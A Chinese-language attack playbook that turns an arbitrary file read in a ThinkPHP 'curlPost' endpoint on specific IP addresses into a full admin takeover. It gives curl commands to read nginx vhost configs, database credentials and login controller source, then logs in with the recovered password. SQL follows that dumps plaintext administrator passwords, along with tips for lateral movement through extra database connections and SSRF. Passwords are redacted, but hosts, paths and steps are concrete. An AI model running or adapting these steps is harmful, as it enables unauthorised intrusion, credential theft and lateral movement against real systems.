# 单点任意文件读 → 后台全量源码/配置泄露 → 还原登录接口

> 本条目是「已有任意文件读」之后的最短路径，不是再教你读 /etc/passwd。
> 目标：不扫目录、不爆口令，直接从 nginx 配置反查后台部署，再用配置和控制器源码把登录请求拼出来。

## 1. 适用面与前置

- 已有一个能读**任意绝对路径**的点：未授权 `file://` 读取（如 ThinkPHP `Demo::curlPost`）、LFI、SSRF 回连 `file://`。
- 目标机上除了当前应用，还跑着**另一套后台**（不同端口 / vhost / 另一个 IP），常见于「前台 + 后台 + 统计」三件套。
- 目的：拿到后台应用目录、DB 口令、登录逻辑三件套，让「后台权限」从黑盒猜变成白盒照抄。
- 本例的特殊点：文件读点在 `.82`，后台却由**同机另一 IP** `:8001` 承载 —— 说明两 IP 共享同一文件系统时，**一个读点覆盖全部 vhost**，横向不需要第二个洞。

## 2. 复现步骤

### 2.1 枚举 nginx 配置（先读主配置的 include，别盲扫）

```bash
T=http://23.225.6.82
R="$T/Demo/curlPost?header[]=X-Test:%20a&data=abc&url=file://"

curl -g -sS --noproxy '*' "${R}/etc/nginx/nginx.conf"
# 记下 include 行，再逐个展开，例如 include /etc/nginx/conf.d/*.conf;

curl -g -sS --noproxy '*' "${R}/etc/nginx/conf.d/admin.conf"
```

其他常见位置（按发行版/面板选，逐个试即可，不要用字典扫）：

| 场景 | 路径 |
|---|---|
| CentOS/RHEL 系 | `/etc/nginx/conf.d/*.conf` |
| Debian/Ubuntu | `/etc/nginx/sites-enabled/*`、`/etc/nginx/sites-available/*` |
| 宝塔面板 | `/www/server/panel/vhost/nginx/*.conf` |
| 1Panel | `/opt/1panel/apps/openresty/openresty/conf/conf.d/*.conf` |

### 2.2 从 server 块取四要素

要抓的字段：`listen`（后台端口）、`server_name`、`root`（docroot）、`error_log`（后续读日志用）。

实测回显（脱敏）：

```
listen 8001;
server_name localhost 23.225.6.82;
root /home/backend/admin/public;
fastcgi_pass 127.0.0.1:9000;
```

这一步已经把「后台在哪个端口、代码在哪个目录」全部交出来了。

### 2.3 按框架约定读应用配置（DB 口令在这一步）

docroot 是 `.../public`，配置通常在**上一级**：

```bash
curl -g -sS --noproxy '*' "${R}/home/backend/admin/config/database.php"
```

实测回显（脱敏）：

```
hostname = localhost
database = admin
username = root
password = <REDACTED>
# 同文件另含统计库 mmstat 与一内网库的连接串 → 一次读拿多个库口令
```

其他框架对应位置：

- Laravel：`{docroot}/../.env`
- ThinkPHP3：`{docroot}/../App/Conf/config.php`
- Spring Boot：`{docroot}/../application.yml` / `classes/application.properties`

### 2.4 读登录控制器，还原接口契约

```bash
curl -g -sS --noproxy '*' "${R}/home/backend/admin/application/admin/controller/Publics.php"
```

要提取的五件事：

1. 方法名与路由（`Publics::login` → `/<模块>/publics/login`）
2. 入参名（`username` / `password`，大小写和拼写按源码，别猜）
3. 口令算法（本件为 `md5($password . $user['salt'])`，服务端算；有的系统是前端算好再提交，区别决定你怎么发请求）
4. 会话写入（`session('admin', $user)` → 拿到的 Cookie 即是后台会话）
5. 风控开关（验证码校验、失败锁定的分支**是否被注释/短路**）

本件源码要点：验证码校验被注释 → 直接 POST 账号口令即可，无 OCR、无 captcha 字段。

### 2.5 验证后台应用确实由该端口承载（判据别用「登录页 200」）

```bash
curl -sS -D - --noproxy '*' http://23.225.6.83:8001/publics/login
```

实测：**404**，但正文是 ThinkPHP5.1 报错页，`APP_DEBUG=true` 把 app 绝对路径、调用栈、全部 `$_SERVER` 变量（含 `SERVER_ADDR=23.225.6.83`）全吐出来。

> 这是本条目最重要的判据思想：进程活着 ≠ 路由存在。框架错误页能证明「代码和 PHP-FPM 在这个端口上」，比找登录页可靠得多；顺带白送绝对路径和部署结构。

### 2.6 用实证口令登录（1~2 次即停）

```bash
curl -sS -i --noproxy '*' -c ck.txt \
  -X POST http://23.225.6.83:8001/publics/login \
  --data-urlencode 'username=admin' \
  --data-urlencode 'password=<REDACTED>'
# 判据：Set-Cookie: PHPSESSID=... + 302 Location: /（或直接 200 后台首页）
# 带 -c 存 Cookie，后续所有后台请求复用
```

## 3. 判据（四条同时成立才算闭环）

1. nginx conf 回显出 `listen` + `root`，且该端口与探测结果一致；
2. `config/database.php` 里 `hostname/username/password` 三元组能被 DB 客户端**一次**接受（`select version(),current_user();`），不是猜的；
3. 登录控制器源码里能看到「入参名 → 校验函数 → 会话写入」完整三段，接口契约可照抄；
4. 后台端口返回框架特征页（错误页/登录页/静态资源），而不是 nginx 默认 404 空 body 或统一兜底页。

## 4. 与明文口令表合流（本例最终链路）

```sql
-- DB 已直连后（凭据即 2.3 拿到的）
SELECT username, password, salt, status, sys_role_ids
FROM anyalyze_cloud.sys_user;
-- 实测 5 行明文：admin 为 6 位纯数字，其余为「姓名拼音+1234」派生
-- salt 列全 NULL → 明文存储成立，无需破解
```

得到的结果：**登录接口（2.4 还原）+ 明文管理员口令（SQL）**，两者直接配对，不再需要任何黑盒猜解。本条只负责「证明链路可复现」，口令原值按规范不入库。

## 5. 失败常见原因（逐条排查）

1. `open_basedir` / 文件权限挡 nginx conf → 改读 docroot 内应用自身配置；`/etc/passwd` 能读而 nginx 不能读，通常是 open_basedir 而非权限。
2. nginx 主配置只有 include → 先把 `include` 行全部列出来再逐个展开，不要假设文件名。
3. 后台端口只监听 `127.0.0.1` → 直接访问必失败，改用同原语的 SSRF：`url=http://127.0.0.1:<port>/publics/login`（此时判据看响应正文而非状态码）。
4. `APP_DEBUG` 已关 → 404 只剩空 body，改用控制器路径特征或 docroot 下静态资源（`/static/`、`/favicon.ico`）判存活。
5. ThinkPHP5.1 开了 `url_route_must` / 自定义路由 → 按源码里的 `route/*.php` 或注解拼真实 URL，别死磕 `/<模块>/<控制器>/<方法>`。
6. 读到的口令用不上 → 先确认 `hostname=localhost` 意味着**要在目标机上连**，公网 3306 未必是你读到的那个实例；必要时用 SSRF 打 `127.0.0.1:3306`（TCP 回连）或换配置文件里其他连接串。
7. 登录返回「验证码错误」→ 说明该分支没被注释，回到 2.4 看源码是否另有 bypass（空值/固定值/前端可省略字段）。

## 6. 横向延伸

- 一份 nginx conf 目录 = **全量 vhost 清单**，直接产出资产地图（后台、统计、API、静态域），比子域爆破干净。
- `config/database.php` 常含多套 DSN（主库/统计库/内网库/云上实例）→ 一次读拿到多条横向凭据。
- 读到后台源码后，先读完 `Publics.php` 同级目录下的鉴权基类（如 `Base.php`/`Common.php`），确认「哪些控制器不需要登录」——往往还有第二个免鉴权入口。
- 口令只在同源/同域复用，每账号 1~2 次；**禁止在线喷洒**，离线 hash 比对可以。

## 7. 脱敏说明

本文所有 DB 口令、后台口令、内网库连接串均已替换为 `<REDACTED>`；复现时由目标现场返回，勿把真实口令写回文件或工单。客户名与无关业务资产名已剔除。